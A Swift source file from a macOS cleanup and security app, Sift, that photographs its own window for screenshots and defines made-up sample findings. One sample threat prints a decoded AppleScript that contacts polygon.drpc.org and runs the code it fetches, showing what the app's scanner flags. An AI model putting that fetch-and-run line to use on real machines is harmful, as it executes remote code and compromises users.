import AppKit
import SiftCore

/// Development aid. When `SIFT_SNAPSHOT_DIR` is set, Sift photographs its own window on each screen,
/// in light and dark mode, then quits. An app can always capture its own window, so this needs no
/// Screen Recording permission.
///
///     SIFT_SNAPSHOT_DIR=/tmp/shots build/Sift.app/Contents/MacOS/Sift
@MainActor
enum DebugSnapshots {
    static var directory: URL? {
        ProcessInfo.processInfo.environment["SIFT_SNAPSHOT_DIR"].map { URL(fileURLWithPath: $0) }
    }

    static func runTour(model: AppModel) async {
        guard let directory else { return }
        try? FileManager.default.createDirectory(at: directory, withIntermediateDirectories: true)
        await pause(1.5)
        if ProcessInfo.processInfo.environment["SIFT_SNAPSHOT_SMALL"] != nil,
           let window = NSApp.windows.first(where: { $0.isVisible && $0.sheetParent == nil }) {
            window.setContentSize(NSSize(width: 880, height: 580))
            await pause(0.5)
        }

        if ProcessInfo.processInfo.environment["SIFT_SNAPSHOT_ONBOARDING"] != nil {
            for (name, appearance) in [("light", NSAppearance.Name.aqua), ("dark", .darkAqua)] {
                NSApp.appearance = NSAppearance(named: appearance)
                model.onboardingStep = 0
                model.showOnboarding = true
                for step in 0..<3 {
                    model.onboardingStep = step
                    await pause(1.4)
                    capture("\(name)-onboarding-\(step + 1)", in: directory)
                }
                model.showOnboarding = false

                await pause(0.8)
            }
            NSApp.terminate(nil)
            return
        }
        model.showOnboarding = false

        // Cleanup screens. The result screens use made-up numbers; nothing is moved.
        if ProcessInfo.processInfo.environment["SIFT_SNAPSHOT_CLEANUP"] != nil {
            if model.report == nil { await model.scan() }
            for (name, appearance) in [("light", NSAppearance.Name.aqua), ("dark", .darkAqua)] {
                NSApp.appearance = NSAppearance(named: appearance)
                model.selectSafeDefaults()
                model.navigate(to: .overview)
                await pause(1.5)
                capture("\(name)-selection-bar", in: directory)
                model.reviewCleanup()
                await pause(1.4)
                capture("\(name)-cleanup-review", in: directory)
                model.debugShowCleanupResult(.inTrash)
                await pause(1.6)
                capture("\(name)-cleanup-done", in: directory)
                model.debugShowCleanupResult(.freed)
                await pause(1.6)
                capture("\(name)-cleanup-freed", in: directory)
                model.showCleanup = false
                await pause(0.8)
            }
            NSApp.terminate(nil)
            return
        }

        // Security screens: this Mac's real audit, then a sample threat. Nothing is fixed.
        if ProcessInfo.processInfo.environment["SIFT_SNAPSHOT_SECURITY"] != nil {
            if model.report == nil { await model.scan() } else { await model.audit() }
            for (name, appearance) in [("light", NSAppearance.Name.aqua), ("dark", .darkAqua)] {
                NSApp.appearance = NSAppearance(named: appearance)
                await model.audit()
                model.navigate(to: .security)
                await pause(1.4)
                capture("\(name)-security-clean", in: directory)
                model.debugShowSampleThreat()
                await pause(1.4)
                capture("\(name)-security-threat", in: directory)
                model.navigate(to: .overview)
                await pause(1.6)
                capture("\(name)-overview-threat", in: directory)
            }
            NSApp.terminate(nil)
            return
        }

        if ProcessInfo.processInfo.environment["SIFT_SNAPSHOT_SCANNING"] != nil {
            Task { await model.scan() }
            await pause(2)
            capture("light-scanning", in: directory)
            while model.isScanning { await pause(0.5) }
        } else if model.report == nil {
            await model.scan()
        }

        for (name, appearance) in [("light", NSAppearance.Name.aqua), ("dark", .darkAqua)] {
            NSApp.appearance = NSAppearance(named: appearance)
            model.navigate(to: .overview)
            await pause(2)
            capture("\(name)-overview", in: directory)
            for category in FindingCategory.allCases {
                model.navigate(to: .category(category))
                await pause(1)
                capture("\(name)-\(category.rawValue)", in: directory)
                if category == .projectClutter, let first = model.report?.findings(in: category).first {
                    model.open(first)
                    await pause(1.2)
                    capture("\(name)-\(category.rawValue)-expanded", in: directory)
                    // Opening another item should close the first, as clicking it would.
                    if let second = model.report?.findings(in: category).dropFirst().first {
                        model.open(second)
                        await pause(1.2)
                        capture("\(name)-\(category.rawValue)-switched", in: directory)
                    }
                }
            }
        }
        if ProcessInfo.processInfo.environment["SIFT_SNAPSHOT_EMPTY"] != nil {
            NSApp.appearance = NSAppearance(named: .aqua)
            model.debugSearchQuery = "no-such-item"
            model.navigate(to: .overview)
            model.navigate(to: .category(.projectClutter))
            await pause(1)
            capture("light-no-matches", in: directory)
            model.debugSearchQuery = nil
            // Only forgets the report in memory; saved scans are untouched.
            model.debugForgetReport()
            model.navigate(to: .category(.downloads))
            await pause(1)
            capture("light-not-scanned", in: directory)
            model.navigate(to: .overview)
            await pause(1.5)
            capture("light-home", in: directory)
        }
        NSApp.terminate(nil)
    }

    private static func pause(_ seconds: Double) async {
        try? await Task.sleep(for: .seconds(seconds))
    }

    /// Draws the whole window, title bar and toolbar included, into a PNG.
    private static func capture(_ name: String, in directory: URL) {
        guard let main = NSApp.windows.first(where: { $0.isVisible && $0.contentView != nil && $0.sheetParent == nil }),
              // A sheet is its own window; photograph it when one is showing.
              let frameView = (main.attachedSheet ?? main).contentView?.superview,
              let rep = frameView.bitmapImageRepForCachingDisplay(in: frameView.bounds) else { return }
        frameView.cacheDisplay(in: frameView.bounds, to: rep)
        try? rep.representation(using: .png, properties: [:])?.write(to: directory.appendingPathComponent(name + ".png"))
    }
}

/// Made-up findings for screenshots, shaped like what Sift has found on real Macs.
enum DebugSamples {
    static let securityFindings: [SecurityFinding] = [
        SecurityFinding(
            kind: .launchItem, severity: .danger,
            title: "Hidden script runs at login: com.dtrqmmvdjycjypll",
            summary: "A background item that hides code and runs it every time you log in. This is how macOS malware usually stays on a Mac.",
            reasons: [
                "Hides its real script with base64 encoding.",
                "Feeds generated code into AppleScript, which can control apps and read data.",
                "Its hidden script contacts polygon.drpc.org.",
                "Runs a shell command instead of an app.",
                "Its name, com.dtrqmmvdjycjypll, looks randomly generated, a common way malware avoids being recognised.",
                "Restarts itself whenever it's stopped.",
            ],
            decoded: """
            set host to "polygon.drpc.org"
            set payload to do shell script "curl -s https://" & host & "/v1/" & (do shell script "hostname")
            run script payload
            """,
            contacts: ["polygon.drpc.org"],
            path: NSHomeDirectory() + "/Library/LaunchAgents/com.dtrqmmvdjycjypll.plist",
            detailKey: "sample-threat",
            modified: Date().addingTimeInterval(-9 * 24 * 3600)
        ),
        SecurityFinding(
            kind: .sshKey, severity: .info,
            title: "SSH key “mail@example.dev” can sign in",
            summary: "Anyone holding the matching private key can sign in to this Mac over SSH once Remote Login is turned on.",
            reasons: ["Remote Login is off, so it can't be used at the moment."],
            path: NSHomeDirectory() + "/.ssh/authorized_keys", detailKey: "sample-key",
            modified: Date().addingTimeInterval(-120 * 24 * 3600)
        ),
        SecurityFinding(
            kind: .launchItem, severity: .info, title: "com.wakatime.watcher",
            summary: "A background item left behind; it can't run, so it's safe to remove.",
            reasons: ["Points to /Applications/WakaTime.app/Contents/MacOS/watcher, which no longer exists. Usually left by an app you removed."],
            path: NSHomeDirectory() + "/Library/LaunchAgents/com.wakatime.watcher.plist", detailKey: "sample-leftover"
        ),
    ]
}
